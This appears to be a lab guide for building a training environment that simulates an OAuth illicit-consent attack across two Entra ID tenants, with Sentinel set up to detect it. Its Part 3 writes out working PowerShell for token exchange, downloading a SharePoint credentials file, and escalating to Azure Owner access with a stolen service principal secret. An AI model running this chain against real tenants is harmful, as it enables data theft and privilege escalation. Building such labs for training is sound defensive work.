# Lab Setup Guide: Reproducing the Environment

This guide describes how to rebuild the full lab environment from scratch: two Entra ID tenants, the rogue application, the victim organization's resources, and Microsoft Sentinel. It assumes familiarity with Azure CLI (`az`) and PowerShell.

## Prerequisites

- Two separate Microsoft 365 / Entra ID tenants with Global Administrator access to each (a free Microsoft 365 Developer Program tenant works well for both; each grants 25 free E5 Developer licenses)
- An Azure subscription attached to the victim tenant (Tenant B), with Owner-level access, needed to deploy a Log Analytics Workspace and Sentinel
- Azure CLI installed and authenticated (`az login --use-device-code --allow-no-subscriptions --tenant <tenant-id>`)
- PowerShell (used for OAuth token exchange steps; `az rest` proved unreliable for the token endpoint calls specifically, `Invoke-RestMethod` is used instead throughout)

---

## Part 1: Tenant A (hostile tenant) - the rogue application

No subscription is required in this tenant.

1. Log in: `az login --use-device-code --allow-no-subscriptions --tenant <tenant-A-id>`
2. Register the multi-tenant app:
   ```
   az ad app create --display-name "SharePoint Sync Assistant" --sign-in-audience AzureADMultipleOrgs --web-redirect-uris "http://localhost:8400"
   ```
3. **Important**: verify the redirect URI landed under the "Web" platform, not "SPA". If it shows as SPA (a known CLI quirk), fix it via Graph:
   ```
   az rest --method PATCH --uri "https://graph.microsoft.com/v1.0/applications/<object-id>" --headers "Content-Type=application/json" --body '{"web": {"redirectUris": ["http://localhost:8400"]}, "spa": {"redirectUris": []}}'
   ```
4. Add delegated Microsoft Graph permissions (Sites.Read.All, Files.Read.All, offline_access). The Microsoft Graph resource ID and these three permission IDs are fixed, publicly documented values that are identical across every Microsoft tenant, they are not specific to this environment:
   ```
   az ad app permission add --id <app-id> --api <graph-resource-id> --api-permissions <sites-read-all-id>=Scope <files-read-all-id>=Scope <offline-access-id>=Scope
   ```
   (Look these up in Microsoft's Graph permissions reference, or via `az ad sp show --id 00000003-0000-0000-c000-000000000000` in your own tenant.)
5. Create a client secret:
   ```
   az ad app credential reset --id <app-id> --display-name "rogue-secret" --years 1
   ```
   Save the returned `password` value securely.

The consent URL template (used later from Tenant B):
```
https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=<app-id>&response_type=code&redirect_uri=http://localhost:8400&response_mode=query&scope=https://graph.microsoft.com/Sites.Read.All%20https://graph.microsoft.com/Files.Read.All%20offline_access&state=12345
```

---

## Part 2: Tenant B (victim tenant, "Contoso Corp")

### 2.1 Users

Create two users (Microsoft 365 admin center, or Graph API):
- **Sales Engineer** (non-admin, standard user, licensed with E5 Developer for SharePoint access)
- **IT Helpdesk Associate** (assigned the **Cloud Application Administrator** Entra role, scoped rights sufficient to review and approve app consent requests, deliberately not Global Admin)

### 2.2 SharePoint site and mock files

1. Create a private Team site, e.g. "Finance-MA-Confidential"
2. Add the Sales Engineer as a member
3. Upload a few mock "sensitive" documents (any short filler content is fine)
4. Upload a mock credentials file, e.g. `Connector_Credentials_DO_NOT_SHARE.xlsx`, containing placeholder text describing a fictitious Tenant ID / Client ID / Client Secret for the automation app registration created below

### 2.3 The legitimate automation identity (later stolen)

1. Register an app in Tenant B, e.g. "Finance-Reporting-Connector"
2. Create a resource group, e.g. `rg-TryHackMe`
3. Assign the app's service principal an **Owner** role scoped to that resource group (this is the intentional misconfiguration the scenario hinges on; a real deployment should use a scoped Contributor role instead):
   ```
   az role assignment create --assignee <connector-app-id> --role "Owner" --scope "/subscriptions/<sub-id>/resourceGroups/<rg-name>"
   ```
4. Create a client secret for this app, and place its actual Client ID and secret value into the mock `Connector_Credentials_DO_NOT_SHARE.xlsx` file from step 2.2

### 2.4 Consent policy note

Modern Entra ID tenants block non-admin self-consent to unverified-publisher apps by default (Microsoft's 2025-2026 Secure Future Initiative hardening). This is expected, do not try to bypass it. Instead, enable the **Admin Consent Workflow** so the flow correctly routes through a reviewer:

Entra admin center → Enterprise applications → User settings (or Consent and permissions → Admin consent settings) → enable "Users can request admin consent" → set the IT Helpdesk Associate as a reviewer.

### 2.5 Microsoft Sentinel

1. Create a Log Analytics Workspace and enable Microsoft Sentinel on it
2. Install and enable the **Microsoft Entra ID** connector, both Sign-in logs and Audit logs
3. Install and enable the **Office 365** connector, SharePoint at minimum
4. **Important**: the Entra ID connector's default sign-in log toggle does not necessarily cover service principal sign-ins. Ensure the connector's service principal sign-in log option is separately enabled, otherwise client-credentials-flow authentications (Part 3, step 3 below) will not appear anywhere in Sentinel, they land in a distinct table (`AADServicePrincipalSignInLogs`), not `SigninLogs`.
5. Verify ingestion with `SigninLogs | take 10`, `AuditLogs | take 10`, `OfficeActivity | take 10` in the Sentinel Logs blade

---

## Part 3: Executing the attack chain

### Step 1: Consent flow (as the Sales Engineer)

1. In a private/incognito browser window, sign in as the Sales Engineer and navigate to the consent URL from Part 1
2. Since self-consent is blocked, submit an admin consent request (with any justification text)
3. Sign in as the IT Helpdesk Associate, go to Enterprise applications → Admin consent requests, approve the pending request
4. Return to the Sales Engineer's browser session and revisit the same consent URL; it will now complete normally
5. Copy the `code=` value from the resulting redirect URL (valid for roughly 10 minutes)

### Step 2: Token exchange (PowerShell)

```powershell
$body = @{
  grant_type    = "authorization_code"
  code          = "<authorization-code>"
  redirect_uri  = "http://localhost:8400"
  client_id     = "<rogue-app-client-id>"
  client_secret = "<rogue-app-secret>"
  scope         = "https://graph.microsoft.com/Sites.Read.All https://graph.microsoft.com/Files.Read.All offline_access"
}
$response = Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/common/oauth2/v2.0/token" -Body $body -ContentType "application/x-www-form-urlencoded"
```

### Step 3: Browse and download files via Graph (PowerShell)

```powershell
$headers = @{ Authorization = "Bearer $($response.access_token)" }
$site = Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/sites?search=Finance-MA-Confidential" -Headers $headers
$drive = Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/sites/$($site.value[0].id)/drive" -Headers $headers
Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/drives/$($drive.id)/root/children" -Headers $headers
# Download the credentials file using its item id from the listing above
Invoke-WebRequest -Uri "https://graph.microsoft.com/v1.0/drives/$($drive.id)/items/<file-item-id>/content" -Headers $headers -OutFile "stolen.xlsx"
```

### Step 4: Privilege escalation via the stolen service principal secret (PowerShell)

```powershell
$body2 = @{
  grant_type    = "client_credentials"
  client_id     = "<finance-reporting-connector-client-id>"
  client_secret = "<finance-reporting-connector-secret>"
  scope         = "https://management.azure.com/.default"
}
$spResponse = Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/<tenant-B-id>/oauth2/v2.0/token" -Body $body2 -ContentType "application/x-www-form-urlencoded"
$spHeaders = @{ Authorization = "Bearer $($spResponse.access_token)" }
Invoke-RestMethod -Uri "https://management.azure.com/subscriptions/<sub-id>/resourceGroups/<rg-name>?api-version=2021-04-01" -Headers $spHeaders
```

A successful (200 OK) response confirms the escalation: the attacker now holds Owner-level access to Azure resources using only the stolen service principal credential, with no further involvement of the originally phished user.

---

## Troubleshooting notes from the original build

- PowerShell requires backtick line continuation (`` ` ``) or single-line commands, the backslash (`\`) used in bash examples will not work.
- `az rest` intermittently failed on the OAuth token endpoint calls specifically (both authorization_code and client_credentials grants); `Invoke-RestMethod` is more reliable for these two specific calls.
- Service principal sign-ins live in `AADServicePrincipalSignInLogs`, not `SigninLogs`. This is a common point of confusion during investigation.